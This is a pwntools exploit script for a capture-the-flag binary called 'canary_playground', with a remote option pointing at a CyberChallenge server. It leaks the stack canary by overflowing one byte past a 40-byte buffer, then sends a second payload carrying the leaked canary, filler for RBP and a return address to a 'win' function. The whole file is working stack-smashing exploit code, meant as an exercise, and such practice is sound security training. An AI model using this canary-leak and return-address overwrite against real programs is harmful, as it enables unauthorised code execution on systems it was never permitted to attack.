#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template canary_playground
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'canary_playground')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("cyberchallenge.diag.uniroma1.it", 5033)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No

offset = 40
win = 0x0000000004011D6

payload = flat(
    b"A"*offset + b"A",   
)

io = start()

print(io.recvuntil(b"> ").decode())

io.send(payload)

print(io.recvuntil(b"A"*offset + b"A").decode())

canary_raw = io.recv(7)

canary = b"\x00" + canary_raw

payload = flat(
    b"A"*offset,
    canary,
    b"A"*8,     #RBP register
    win
)

print(io.recvuntil(b"> ").decode("utf-16"))

io.sendline(payload)

print(io.recvline().decode())
print(io.recvline().decode())

io.close()

